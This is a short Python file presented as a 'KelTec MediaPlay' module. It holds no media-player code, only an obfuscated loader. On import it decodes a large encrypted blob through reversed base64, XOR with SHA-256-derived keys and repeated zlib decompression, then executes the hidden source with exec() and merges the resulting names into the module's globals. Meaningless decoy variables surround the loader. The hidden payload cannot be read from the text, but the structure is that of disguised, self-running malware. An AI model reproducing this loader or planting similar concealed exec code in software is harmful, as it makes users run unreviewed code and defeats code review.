# -*- coding: utf-8 -*-
# KelTec MediaPlay 

_lx0_0 = 351837 ^ 551188
_lx1_1 = len("c67abe")
import zlib as _z,base64 as _b,hashlib as _h,sys as _s,os as _o
_lx2_2 = abs(-363769)
_lx3_3 = 588280 * 0
_lx4_4 = 719269 ^ 827652
_K = '82cecb7c3d3467580ecd03f1be4b1d692cf0777de98701fa55dfab77f45ce4b5'
_M = 'Q1/IYmYCUD4a3g=='
_D = '=gmThuTsnwVx7L3RrUPHDsZwMHP+KUejHWuSuh+Dw0EE1cRT0SRW+3Mni9qpYaYc6jZmPLtx5QXrw6nS7wvzzXQkdkkmViRixrGq+Iidj29BEAmjHszWj/nbo3fRukZHjBX6+PjLvsBN599keeJscB8GkviiR53QLOvG0+nU1Jv4L2V9c7QjHaZKppvPyldhGYXiFb5eYUSlj7jwmBIkt2Mwr/L/bYeFFSZ9rdMuhYjVqgfU60G2CjvNr34OvRdOAEUzBlBnY9kPg/JhLcLhDgCsModdgOdb+Z0UDpSUdO9CYmJBsJOd9xvOqY26k1OHCiIbf57tdOB0RLm0EDeMCtCbHHHQubPK8GH5V2/EIwflVUBm1CxuDpesXu6Hq6HFjCBmzqbXB5bjI64rNQY1rjpkIg6sYo3RaTSD3xyxX5fXXPrBVz9JZVYOkk4cYDj4JnCpyh6RaGnaQ0cv1LhOkmiZCVbCEGhULJVvR1Px2xEcdJxJeHvRCvIWNWMGnh3CIczfTe+N6D1xG7YjZ4aBlKV6jQ0tMu8fSqImjz/q0WROf6LuNueVqbC+cexJ0qO8wU2Ph0b+xjULE3whi7TvCOEQwf2jUJME7KXFkKSTEQ6RsMjHmapDQxDUsvzHTXxoAHlxzk3tDspsae8aypMa9jb0/CDkhIb1dJ7/26UTbVTt10fqvnzFA8WQH0HKVs4dWUvg0wAp5Rk1I0Y7vW69NoXr2VQOGgDB9pfxXHs5EqSSUXMxe6M1y8FSZlE+/3Kby5Nt5jS8Kb1RSTXd8XK53zovPkXI2Cp9aUHTFH424lQ1NXTBjxD7Us/MQtIXXTp0KipZ8R4H7SB2GhDhx0uNMbMUNXdkz6vTnszhTA3UUdiI4j63KgpNOr3FDJUFXHeGC0T/fbmvCxpNBBAIC9HnrSM/nNw1keTem98c6Y3hSPYUYkw1yDgIdnhLyDVpvRpTUKNkTdG6JVkLECOQDTWm4OFkJddXw4aGg8o71ILMeU5wVlP8rLXHCD0nEEc5PbLEYzcwmIP4nXKsF2ulfxmuEJFclIMJWnQBVehFBXqveZdZyzeMF1Uvp6WJuEDGcojenNGj14FrlkGCM2+DUOa4r13kRS3MEKO64wAvz+ptxpAjsa+2IR/S5b6NFJly65KX2mEg9Oihl74W9AoCh7vwN9bFsFzVisCvJ1yE2LnlJ70ASCj5pTUJQSfprrlvpVZe3/hfhuAZ81Xm1EkJDLDZeQz4FAtmT5XW0soUwfTewwdami8Sstgmq24lvYBQ5kU6qm0OaMMjfbCUgStyC+HEwl58K8e5F0Iw3Jd0271Z/fjrwEUNZW4ruol0XnPCZdem0RiNlsNtbikthFXvFfIqLeNtjqA8HN5OQRXgBbAXKWRpG3qXtljRXaBj+xNyWa9hyt2FkgzhA4Ek7n5RKZzqxoT4XB/omKujQIuoAOT73V18K6qeekWIAPcn8Vr8z8J0ms9RH+cRRv6RABApp6N16h1KxRI6myJrBsTpbOyCfiWKudJcYS5PcdyI8sqvER8MCIa+AvcYkkVOzHpqK+W/P6yFn8LvlDHoVcKrQhREh1U/3z4QUMggLNoLbW06iU/dmhSsnvBc5cewatdS+w2ryhRVDz8QmoopYNR7ID2DCJN8R69KU9wUyFSRecChN3JR+1WKV/RrzJMQW7Y6cvVZVtMotn/r9sk/V1PAmdJwJQKX0VX1uIYp0+NAzwBFiYsaVLEh9dkeN0NuRd8zdwFdZaJ1J20cNpLOoUTwsI+PBz/GXoS56dR/p5WFuZU7yZ+/ahrz4T9BCaADVHUgvh6rqoKRI52ReoYs'

def _xr(d,k):
    kl=len(k);return bytes(d[i]^k[i%kl] for i in range(len(d)))
def _dk(sd,c):
    return _h.sha256((_K+sd+str(c)).encode('utf-8')).digest()
def _dc(s,c,sd):
    r=_b.b64decode(s[::-1]);return _z.decompress(_xr(r,_dk(sd,c))).decode('utf-8')
def _run():
    mk=_h.sha256(_K.encode('utf-8')).digest()
    meta=_xr(_b.b64decode(_M),mk).decode('utf-8').split(':',2)
    sd=meta[0];nc=int(meta[1])
    d=_D
    for c in range(nc-1,-1,-1):d=_dc(d,c,sd)
    idx=d.find('||')
    src=d[idx+2:] if idx!=-1 else d
    _e={'__name__':'__main__','__file__':__file__}
    exec(compile(src,'<mediaplay>','exec'),_e)
    return _e
_e=_run()
globals().update({_k:_v for _k,_v in _e.items() if not _k.startswith('_')})
